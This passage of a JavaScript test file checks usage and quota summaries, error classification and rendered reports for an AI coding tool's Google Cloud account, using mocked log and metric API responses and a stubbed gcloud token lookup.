    { name: "Neon", remaining_fraction: 0.8, reset_time: "2026-12-08T00:00:00Z" },
    { name: "Flash", remaining_fraction: 0.25, reset_time: "2026-12-02T00:00:00Z" }
  ]));
  assert.equal(q.reported, true);
  assert.equal(q.lowest.name, "Flash");
  assert.equal(summarizeQuota(null).reported, false);
});

test("summarizeUsage totals by model and day inside the window", async () => {
  const { summarizeUsage } = await import("../scripts/lib/account.mjs");
  const now = Date.parse("2026-12-01T12:00:00Z");
  const row = (ts, model, input, extra = {}) => ({ ts, jobId: ts + model, model, input, cached: 10, output: 5, thinking: 2, total: input + 5, ...extra });
  const s = summarizeUsage(
    [row("2026-10-01T12:00:00Z", "old", 999), row("2026-11-30T12:00:00Z", "a", 100, { authMethod: "gcp", quotaProject: "p1" }), row("2026-12-01T10:00:00Z", "a", 50), row("2026-12-01T11:00:00Z", "b", 400)],
    { days: 30, now }
  );
  assert.equal(s.total.runs, 3);
  assert.equal(s.total.input, 550);
  assert.deepEqual(s.byModel.map(([m]) => m), ["b", "a"]);
  assert.equal(s.byModel[1][1].runs, 2);
  assert.deepEqual(s.projects, ["p1"]);
});

test("billing-disabled errors classify as quota, and the quota hint fits the sign-in", async () => {
  const r = classifyRun({ exitCode: 1, stdout: "", stderr: "error: PERMISSION_DENIED: BILLING_DISABLED for project p1" });
  assert.equal(r.outcome, "quota");
  const gcp = renderFailure({ job: { id: "j", model: "m", policyLabel: "x", signIn: { authMethod: "gcp", quotaProject: "p1" } }, classified: r, stderr: "" });
  assert.match(gcp, /Google Cloud sign-in \(project `p1`\)/);
  assert.doesNotMatch(gcp, /use `\/usage` to see/);
  const consumer = renderFailure({ job: { id: "j", model: "m", policyLabel: "x" }, classified: r, stderr: "" });
  assert.match(consumer, /use `\/usage` to see remaining quota/);
});

function fakeFetch(routes) {
  const calls = [];
  const fn = async (url, init = {}) => {
    calls.push({ url: String(url), body: init.body ? JSON.parse(init.body) : null, auth: init.headers?.Authorization });
    const route = routes.find((r) => r.match(String(url), init.body ? JSON.parse(init.body) : null));
    const { status = 200, body = {} } = route ? route.reply(String(url), init.body ? JSON.parse(init.body) : null) : { status: 404 };
    return { status, json: async () => body };
  };
  return { fn, calls };
}

const logEntry = (model, quotaType, { prompt = 1000, cached = 400, out = 10, think = 5, client = "antigravity_cli", ts = "2026-12-01T15:00:00Z", status = "OK" } = {}) => ({
  timestamp: ts,
  labels: { client_name: client, user_id: "u1", model },
  jsonPayload: { experience: model, metadata: { callStartTime: ts, quotaType, status, promptTokenCount: String(prompt), cachedContentTokenCount: String(cached), candidatesTokenCount: String(out), thoughtsTokenCount: String(think) } }
});

test("project-wide usage pages through inference logs and splits included from overage", async () => {
  const { accountUsage } = await import("../scripts/lib/cloud.mjs");
  const { renderAccountUsage } = await import("../scripts/lib/render.mjs");
  const now = new Date("2026-12-01T20:00:00Z");
  const ws = Math.floor(Date.parse("2026-12-01T14:00:00Z") / 1000);
  const { fn, calls } = fakeFetch([
    {
      match: (u) => u.includes("entries:list"),
      reply: (_u, b) =>
        b.pageToken
          ? { body: { entries: [logEntry("gemini-4-neon-high", "REGULAR_QUOTA"), logEntry("gemini-3.5-flash-lite", "REGULAR_QUOTA", { client: "antigravity_hub", cached: 0 })] } }
          : { body: { entries: [logEntry("gemini-4-neon-high", "OVERAGE_QUOTA"), logEntry("gemini-4-neon-high", undefined, { status: "ERROR" })], nextPageToken: "p2" } }
    },
    { match: (u) => u.includes("metricDescriptors"), reply: () => ({ body: { metricDescriptors: [{ type: "discoveryengine.googleapis.com/quota/ratev2/agentic_wtu_tier_x/limit" }, { type: "discoveryengine.googleapis.com/quota/ratev2/agentic_wtu_tier_x/net_usage" }] } }) },
    {
      match: (u) => u.includes("timeSeries") && decodeURIComponent(u).includes("tier_x/limit"),
      reply: () => ({ body: { timeSeries: [{ metric: { labels: { limit_name: "TierX", window_size: "7d", regional_location: "us" } }, points: [{ value: { int64Value: "1000" } }] }] } })
    },
    {
      match: (u) => u.includes("timeSeries") && decodeURIComponent(u).includes("tier_x/net_usage"),
      reply: () => ({
        body: {
          timeSeries: [
            { metric: { labels: { limit_name: "TierX", regional_location: "us", window_size: "7d", window_start_time: String(ws) } }, points: [{ value: { int64Value: "1003" } }] },
            { metric: { labels: { limit_name: "TierX", regional_location: "us", window_size: "7d", window_start_time: String(ws + 1) } }, points: [{ value: { int64Value: "5" } }] },
            { metric: { labels: { limit_name: "TierX", regional_location: "us", window_size: "7d", window_start_time: String(ws - 30 * 86400) } }, points: [{ value: { int64Value: "9999" } }] }
          ]
        }
      })
    }
  ]);
  const r = await accountUsage({ project: "my-proj-123", days: 7, token: "tok", fetchFn: fn, now });
  assert.equal(calls.filter((c) => c.url.includes("entries:list")).length, 2);
  assert.ok(calls.every((c) => c.auth === "Bearer tok"));
  assert.match(calls[0].body?.filter ?? calls.find((c) => c.body)?.body.filter, /businessaicode\.googleapis\.com%2Finference_response/);
  const t = r.summary.total;
  assert.deepEqual([t.calls, t.included, t.overage, t.errors], [4, 2, 1, 1]);
  assert.equal(t.uncached, 600 * 3 + 1000);
  assert.equal(t.cached, 400 * 3);
  assert.deepEqual(r.summary.byClient.map(([c]) => c), ["antigravity_cli", "antigravity_hub"]);
  assert.equal(r.quota.length, 1);
  assert.equal(r.quota[0].used, 1003, "largest open window, expired one ignored");
  assert.equal(r.quota[0].resetsAt, new Date((ws + 7 * 86400) * 1000).toISOString());
  const text = renderAccountUsage(r);
  assert.match(text, /`TierX` \(7d window, us\): 1\.0k of 1\.0k used \(100\.3%\)/);
  assert.match(text, /Included quota is used up/);
  assert.match(text, /1 call ended in an error/);
  assert.doesNotMatch(text, /\$/);
});

test("project-wide usage reports refusals, empty logs and a missing gcloud plainly", async () => {
  const { CloudError, accountUsage, gcloudAccessToken } = await import("../scripts/lib/cloud.mjs");
  const { renderAccountUsage } = await import("../scripts/lib/render.mjs");
  const denied = fakeFetch([{ match: () => true, reply: () => ({ status: 403, body: { error: { message: "Permission denied" } } }) }]);
  await assert.rejects(accountUsage({ project: "my-proj-123", days: 7, token: "t", fetchFn: denied.fn }), (e) => e instanceof CloudError && /HTTP 403.*Logs Viewer/.test(e.message));
  await assert.rejects(accountUsage({ project: "Bad_Project", days: 7, token: "t", fetchFn: denied.fn }), /Not a valid Google Cloud project ID/);
  const empty = fakeFetch([
    { match: (u) => u.includes("entries:list"), reply: () => ({ body: {} }) },
    { match: (u) => u.includes("metricDescriptors"), reply: () => ({ body: {} }) }
  ]);
  const r = await accountUsage({ project: "my-proj-123", days: 7, token: "t", fetchFn: empty.fn });
  const text = renderAccountUsage(r);
  assert.match(text, /reports no included-quota metrics/);
  assert.match(text, /No `businessaicode\.googleapis\.com\/inference_response` log entries/);
  const enoent = () => ({ error: Object.assign(new Error("spawn gcloud ENOENT"), { code: "ENOENT" }) });
  assert.throws(() => gcloudAccessToken({ spawn: enoent }), /isn't on PATH/);
  const signedOut = () => ({ status: 1, stdout: "", stderr: "not logged in" });
  assert.throws(() => gcloudAccessToken({ spawn: signedOut }), /gcloud auth login/);
  assert.equal(gcloudAccessToken({ spawn: () => ({ status: 0, stdout: "ya29.abcdefghijklmnopqrstuvwxyz\n" }) }), "ya29.abcdefghijklmnopqrstuvwxyz");
});
